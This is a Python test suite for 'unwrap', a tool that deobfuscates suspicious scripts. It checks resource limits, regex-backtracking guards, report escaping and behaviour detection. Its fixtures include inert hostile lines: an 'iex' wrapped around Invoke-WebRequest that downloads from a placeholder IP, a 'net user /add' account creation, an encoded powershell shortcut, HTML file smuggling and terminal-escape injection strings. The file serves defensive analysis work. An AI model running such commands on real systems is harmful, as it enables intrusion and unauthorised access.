"""Hostile input, resource limits, output safety and evidence (0.3.0).

Every fixture is synthetic and built in memory: the "growth" inputs are runs of x, the "malicious"
scripts are inert strings, and nothing is ever run or fetched. Each test of a fix fails on 0.2.0 (a hang,
a crash, a wrong fold or raw escape sequences in the report); the others guard what must not change."""

import contextlib
import io
import json
import os
import re
import struct
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

from unwrap import cli, containers, indicators, transforms as T  # noqa: E402
from unwrap.cli import ASCII, render, to_json  # noqa: E402
from unwrap.engine import MAX_INPUT, unwrap  # noqa: E402
from lnkwriter import make_lnk  # noqa: E402

ENV = {**os.environ, "PYTHONIOENCODING": "utf-8"}


def run_cli(*args, stdin=None):
    return subprocess.run([sys.executable, "-m", "unwrap", "--no-color", *args], cwd=ROOT, env=ENV, input=stdin,
                          capture_output=True)


class Timed:
    """with Timed(self, 5): ... fails the test when the block uses more CPU time than that.

    CPU time of this process, not wall time: backtracking and quadratic folds burn CPU, so they still fail, while
    other suites running in parallel or an antivirus scan no longer can. A block whose work happens in a child
    process must pass clock=time.perf_counter (the child's CPU time is not counted here); none does now."""

    def __init__(self, case, seconds, clock=time.process_time):
        self.case, self.seconds, self.clock = case, seconds, clock

    def __enter__(self):
        self.start = self.clock()

    def __exit__(self, *exc):
        took = self.clock() - self.start
        if exc[0] is None:
            self.case.assertLess(took, self.seconds, f"took {took:.1f} s")


class TimedItself(unittest.TestCase):
    def test_counts_cpu_work_not_waiting(self):
        with Timed(self, 0.5):
            time.sleep(1.0)                                # waiting (a loaded machine, a scan) is not counted
        with self.assertRaises(AssertionError):
            with Timed(self, 0.5):                         # catastrophic backtracking on purpose: about 2 s CPU
                re.match(r"(a+)+$", "a" * 25 + "!")


class RegexFromTheScript(unittest.TestCase):
    """-replace and .replace(/re/) patterns are written by the script, and Python's engine backtracks."""

    def test_catastrophic_patterns_are_not_run(self):
        cases = ["'" + "a" * 40 + "!' -replace '(a+)+$','x'",                  # 0.2.0: 16 s at 26 a's, doubling per a
                 "var s = '" + "a" * 40 + "!'.replace(/(a+)+$/,'x');",
                 "'" + "a" * 5000 + "' -replace 'a*a*a*b',''",                  # polynomial: O(n^4)
                 "'" + "a" * 40 + "!' -replace '(a|a)(a|a)(a|a)(a|a)(a|a)(a|a)(a|a)(a|a)(a|a)(a|a)(a|a)(a|a)b',''"]
        for code in cases:
            with self.subTest(code=code[:40]), Timed(self, 5):
                self.assertIn("replace", unwrap(code).final)                     # left as it was

    def test_linear_patterns_still_fold(self):
        self.assertEqual(unwrap("Write-Output ('aXXbxxc' -replace 'XX','')").final, "Write-Output 'abc'")
        self.assertEqual(unwrap("Write-Output ('a1b22c' -replace '[0-9]+','')").final, "Write-Output 'abc'")
        self.assertEqual(unwrap("Write-Output ('ab' -replace '(a)(b)','$2$1')").final, "Write-Output 'ba'")
        self.assertEqual(unwrap("console.log('a@b#c'.replace(/@|#/g,''))").final, "console.log('abc')")

    def test_the_linear_subset(self):
        for p in ["XYZ", "[@#]", r"\s+", "(a)(b)", "x|y|zz+", "a{3}b", "[^a-z]*", r"\.", "(?:ab)c", "(?P<n>a)",
                  "(?i)ab+"]:
            self.assertTrue(T._linear_regex(p), p)
        for p in ["(a+)+$", "a*a*b", "(a|a)b", r"(a)\1", "(?=a)", "a?a?aa", "(?<n>a)b", "a+b", r"\s+$", "a{2,}b",
                  "(ab)*", "a**", "(?#x)", "(?i)+"]:
            self.assertFalse(T._linear_regex(p), p)

    def test_a_huge_alternation_on_a_huge_subject_is_not_run(self):
        pattern = "|".join("x" * 20 + str(i) for i in range(2000))
        with Timed(self, 5):
            self.assertIn("-replace", unwrap(f"Write-Output ('{'x' * 2_000_000}' -replace '{pattern}','')").final)
        with Timed(self, 5):                                                    # plain text, but case-insensitive
            self.assertIn("-replace", unwrap(f"Write-Output ('{'x' * 2_000_000}' -replace '{'x' * 10_000}y','')").final)

    def test_repeat_counts_are_costed(self):
        cases = ["Write-Output ('" + "a" * 200_000 + "' -replace 'a{100000}b','x')",        # 0.3.0 before: 64 s
                 "Write-Output ('" + ("a" * 49_999 + "x") * 4 + "' -replace 'a{50000,}','x')",  # 22 s
                 "Write-Output ('abc' -replace 'a{99999999999}','x')",                   # OverflowError
                 "var s = 'abc'.replace(/a{99999999999}/g, 'x');"]
        for code in cases:
            with self.subTest(code=code[-30:]), Timed(self, 5):
                self.assertIn("a{", unwrap(code).final)                             # left as it was
        self.assertEqual(unwrap("Write-Output ('a123b' -replace '[0-9]{3}','')").final, "Write-Output 'ab'")


class Growth(unittest.TestCase):
    """A fold may not build a layer larger than MAX_TEXT (20 MB): small inputs used to grow without bound."""

    def assert_bounded(self, code, rule):
        with Timed(self, 30):
            r = unwrap(code)
        self.assertLessEqual(max(len(layer.text) for layer in r.layers), MAX_INPUT)
        self.assertFalse(r.complete)
        self.assertTrue(any(rule in limit for limit in r.limits), r.limits)

    def test_replace_that_multiplies(self):
        self.assert_bounded("'" + "x" * 1000 + "' -replace 'x','" + "y" * 30_000 + "'", "replace")
        self.assert_bounded("Write-Output ('" + "x" * 1000 + "'.Replace('x','" + "y" * 30_000 + "'))", "replace")
        self.assert_bounded("var s = '" + "x" * 1000 + "'.replaceAll('x','" + "y" * 30_000 + "');", "string-methods")
        self.assert_bounded('Execute Replace("' + "x" * 1000 + '", "x", "' + "y" * 30_000 + '")', "string-functions")

    def test_format_join_and_separators(self):
        self.assert_bounded("Write-Output ('" + "{0}" * 1000 + "' -f '" + "y" * 30_000 + "')", "format-operator")
        self.assert_bounded("[char[]](" + ",".join(["65"] * 1000) + ") -join '" + "s" * 30_000 + "'", "char-array")
        self.assert_bounded("(" + ",".join(["'a'"] * 1000) + ") -join '" + "s" * 30_000 + "'", "join")

    def test_batch_and_constant_variables(self):
        self.assert_bounded("@echo off\r\nset a=" + "x" * 1_000_000 + "\r\necho " + "%a%" * 30 + "\r\n",
                            "variable-expansion")
        code = "".join(f"$v{i}='{'x' * 1000}'\n" + f"$v{i};" * 1000 + "\n" for i in range(30))
        self.assert_bounded(code, "constant-variable")

    def test_packer_words(self):
        code = ("eval(function(p,a,c,k,e,d){e=function(c){return c};return p}('" + "0 " * 30 + "',10,1,'"
                + "w" * 1_000_000 + "'.split('|'),0,{}))")
        self.assert_bounded(code, "packer")

    def test_folds_made_before_the_limit_are_kept(self):
        r = unwrap("$a = 'Inv'+'oke'\n" + "'" + "x" * 1000 + "' -replace 'x','" + "y" * 30_000 + "'")
        self.assertIn("'Invoke'", r.final)

    def test_numbers_python_refuses_do_not_crash(self):
        big = "9" * 5000                                                         # int() refuses > 4,300 digits
        for code in (f"Write-Output 'abc'[{big}]", f"'abc'[-1..-{big}] -join ''", f"('{{{big}}}' -f 'a')",
                     f"@echo off\r\nset a=abc\r\necho %a:~{big}%\r\n",
                     f"[Convert]::FromBase64String('QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=') -bxor {big}",
                     f"eval(function(p,a,c,k,e,d){{}}('0',{big},1,'w'.split('|'),0,{{}}))"):
            with self.subTest(code=code[:30]):
                self.assertTrue(unwrap(code).layers)


class Semantics(unittest.TestCase):
    def test_empty_find_matches_the_interpreters(self):
        # Windows PowerShell 5.1: 'abc'.Replace('','x') throws; cscript: Replace("abc","","x") is "abc"
        self.assertIn(".Replace('','x')", unwrap("Write-Output ('abc'.Replace('','x'))").final)
        self.assertEqual(T.vbs_strings('Replace("abc", "", "x")')[0], '"abc"')


class RegexCost(unittest.TestCase):
    """Peeling rules, literal scanners and indicator patterns on input crafted to make them backtrack."""

    def test_literal_scanners(self):
        for code in ("$x = 1\n" + "@'\n" * 40_000, '$x = 1\n' + '@"\n' * 40_000,
                     "var s = 1; var t = '" + "\\x41" * 20_000,
                     "eval(function(p,a,c,k,e,d){" * 20_000,
                     "".join(f"$v{i}='x';$v{i}\n" for i in range(50_000))):
            with self.subTest(code=code[:20]), Timed(self, 10):
                unwrap(code)

    def test_indicators_and_behaviours(self):
        with Timed(self, 5):
            indicators.extract(["a." * 100_000])
        with Timed(self, 5):
            indicators.behaviours([".run(" * 100_000, "net user " * 100_000])

    def test_indicators_still_found(self):
        self.assertEqual(indicators.extract(["mail admin@example.com now"])["emails"], ["admin@example.com"])
        found = {t for t, _, _ in indicators.behaviours(['WScript.CreateObject("WScript.Shell").Run("calc", 0, False)',
                                                         "net user eve P4ss /add"])}
        self.assertTrue({"T1564.003", "T1136 / T1098"} <= found)


def lnk_header(flags: int) -> bytes:
    return containers.LNK_HEADER + struct.pack("<II", flags, 0x20) + b"\0" * 24 + struct.pack("<IiI", 0, 0, 1) + \
        b"\0" * 12


class Containers(unittest.TestCase):
    def test_unclosed_script_tags(self):
        for page in (b"<html>" + b"<script>" * 100_000, b"<html>" + b"<script " * 100_000):
            with Timed(self, 5):
                self.assertIsNone(containers.open_container(page, "x.html"))

    def test_script_blocks_are_read_as_before(self):
        page = ("<html><SCRIPT language=VBScript>\nExecute \"a\"\n</script ><script src=x.js></script>"
                "<script>eval('b')</script><script>never closed").encode()
        c = containers.open_container(page, "x.hta")
        self.assertEqual(c.fields["scripts"], "1 vbscript, 1 javascript")

    def test_smuggling_evidence_on_a_long_line(self):
        page = b"<html><script>var x=1;" + b"a" * 300_000 + b"\nvar f = new Blob([x]); a.download='y'</script>"
        with Timed(self, 5):
            c = containers.open_container(page, "x.html")
        self.assertIn(("T1027.006", "smuggles a file: builds it in the browser and hands it over as a download",
                       "var f = new Blob([x])"), c.findings)

    def test_forged_shell_item(self):
        name = b"A\0" * 32_000                                                   # a long name with no NUL after it
        body = struct.pack("<H", len(name) + 16) + b"\x32\0" + b"\0" * 12 + name
        with Timed(self, 5):
            c = containers.open_container(lnk_header(0x81) + struct.pack("<H", len(body)) + body)
        self.assertEqual(c.kind, "lnk")

    def test_forged_unicode_path(self):
        path = b"A\x01" * 10_000_000                                              # 20 MB, no terminating NUL
        info = struct.pack("<9I", 0x24 + len(path), 0x24, 1, 0, 0, 0, 0, 0x24, 0) + path
        with Timed(self, 5):
            c = containers.read_lnk(lnk_header(0x02 | 0x80) + info)
        self.assertEqual(len(c.fields["target"]), 10_000_000)
        c = containers.read_lnk(lnk_header(0x02 | 0x80) + struct.pack("<9I", 0x2E, 0x24, 1, 0, 0, 0, 0, 0x24, 0)
                                + "C:\\x".encode("utf-16-le") + b"\0\0")
        self.assertEqual(c.fields["target"], "C:\\x")

    def test_a_cut_shell_item_does_not_hide_the_arguments(self):
        idlist = struct.pack("<H", 2) + struct.pack("<H", 40)                   # an item cut after its size
        args = "powershell -enc AAAA"
        c = containers.open_container(lnk_header(0x01 | 0x20 | 0x80) + idlist +
                                      struct.pack("<H", len(args)) + args.encode("utf-16-le"))
        self.assertEqual(c.text, args)


class TimeLimit(unittest.TestCase):
    def test_timeout_stops_a_slow_run(self):
        code = "Write-Output " + "(" * 200 + "'a'" + ")" * 200 + "\n#" + "p" * 3_000_000     # 200 passes
        with Timed(self, 10):
            r = unwrap(code, timeout=0.5)
        self.assertEqual(r.stopped, "time limit (0.5 s) reached")
        self.assertFalse(r.complete)
        self.assertTrue(r.layers)

    def test_cli_flag(self):
        p = run_cli("-c", "Write-Output ('a'+'b')", "--timeout", "0", "--json")
        self.assertEqual(json.loads(p.stdout)["final"], "Write-Output 'ab'")


class OutputSafety(unittest.TestCase):
    HOSTILE = "Write-Host 'a\x1b]0;pwned\x07\x1b[2Jb\x9b31m\u202etxt.exe\u2066x\u200b'\r\nWrite-Host 'next'"

    def test_report_escapes_control_and_bidi_characters(self):
        r = unwrap(self.HOSTILE)
        out = render(r, "evil\x1b[31m.ps1", 0.0, True, False, False, ASCII)
        for ch in "\x1b\x07\x9b\u202e\u2066\u200b":
            self.assertNotIn(ch, out)
        self.assertIn(r"\x1b]0;pwned\x07\x1b[2Jb\x9b31m\u202etxt.exe\u2066x\u200b", out)
        self.assertIn(r"evil\x1b[31m.ps1", out)

    def test_container_fields_cannot_add_lines(self):
        lnk = make_lnk(r"C:\Windows\System32\cmd.exe", "/c echo", workdir="C:\\x\n INDICATORS\n   urls  fake",
                       icon="\x1b[8m")
        p = run_cli("-", stdin=lnk)
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertNotIn(b"\x1b", p.stdout)
        self.assertIn(rb"C:\x\x0a INDICATORS\x0a   urls  fake", p.stdout)

    def test_layers_dir_survives_a_lone_surrogate_and_writes_text_only(self):
        payload = "TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAgAAAAA=="
        with tempfile.TemporaryDirectory() as d:
            p = run_cli("-c", "eval('\\ud800 x');", "--layers-dir", d)
            self.assertEqual(p.returncode, 0, p.stderr)
            self.assertIn(r"\ud800", (Path(d) / "layer-01.txt").read_text(encoding="utf-8"))
            p = run_cli("-c", f"$b = '{payload}'", "--layers-dir", d, "--json")
            self.assertEqual(json.loads(p.stdout)["artifacts"][0]["kind"], "PE executable")
            self.assertTrue(all(re.fullmatch(r"layer-\d\d\.txt", f) for f in os.listdir(d)), os.listdir(d))

    def test_json_is_additive(self):
        lnk = make_lnk(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", " " * 300 + "-c iex 'x'",
                       icon=r"C:\Program Files\Edge\msedge.exe")
        d = json.loads(run_cli("-", "--json", stdin=lnk).stdout)
        for key in ("version", "input", "stopped", "final", "layers", "artifacts", "indicators", "container",
                    "behaviours"):
            self.assertIn(key, d)
        self.assertEqual((d["schema_version"], d["complete"], d["limits_hit"]), (2, True, []))
        by_technique = {b["technique"]: b for b in d["behaviours"]}
        self.assertEqual((by_technique["T1027"]["basis"], by_technique["T1027"]["strength"]),
                         ("container structure", "suspicious"))
        self.assertEqual((by_technique["T1059"]["basis"], by_technique["T1059"]["strength"]), ("keyword", "weak"))
        self.assertIsInstance(by_technique["T1059"]["layer"], int)

    def test_limits_are_reported(self):
        r = unwrap("'" + "x" * 1000 + "' -replace 'x','" + "y" * 30_000 + "'")
        self.assertIn("the analysis above is incomplete", render(r, "x", 0.0, False, False, False, ASCII))
        self.assertFalse(to_json(r, "x", False)["complete"])

    def test_input_is_read_with_a_bound(self):
        with tempfile.TemporaryDirectory() as d:
            big = Path(d) / "big.ps1"
            with open(big, "wb") as f:
                f.truncate(4 * MAX_INPUT + 1)
            err = io.StringIO()
            with Timed(self, 10), contextlib.redirect_stderr(err):   # in this process, so its CPU time is counted
                code = cli.main([str(big)])
        self.assertEqual(code, 2)
        self.assertIn("larger than 80 MB", err.getvalue())


class Detection(unittest.TestCase):
    BENIGN = ("# Nightly backup: execute after midnight\r\n"
              "Write-Output 'We will execute the backup now'\r\n"
              "function Execute-Backup { Copy-Item C:\\Data D:\\Backup -Recurse }\r\n"
              "Execute-Backup\r\n")

    def test_the_word_execute_is_not_code_execution(self):
        found = {d for _, d, _ in indicators.behaviours([self.BENIGN])}
        self.assertNotIn("executes code it built at run time", found)

    def test_vbscript_execute_is_still_found(self):
        for code in ('Execute "WScript.Echo 1"', "x = 1: Execute(s)", "If a Then ExecuteGlobal s",
                     "Call Execute(s)"):
            with self.subTest(code=code):
                found = {d for _, d, _ in indicators.behaviours([code])}
                self.assertIn("executes code it built at run time", found)

    def test_every_behaviour_has_evidence_and_a_layer(self):
        r = unwrap("iex ('Invoke-WebRequest http://203.0.113.9/a' + ' -OutFile x')")
        for b in to_json(r, "x", False)["behaviours"]:
            self.assertTrue(b["evidence"])
            self.assertLess(b["layer"], len(r.layers))


class SourceHygiene(unittest.TestCase):
    def test_no_invisible_or_bidi_characters_in_the_source(self):
        bad = re.compile("[\u200b-\u200f\u202a-\u202e\u2060-\u2069\ufeff]")
        for path in list((ROOT / "unwrap").glob("*.py")) + list((ROOT / "tests").glob("*.py")):
            self.assertIsNone(bad.search(path.read_text(encoding="utf-8")), path)


if __name__ == "__main__":
    unittest.main()
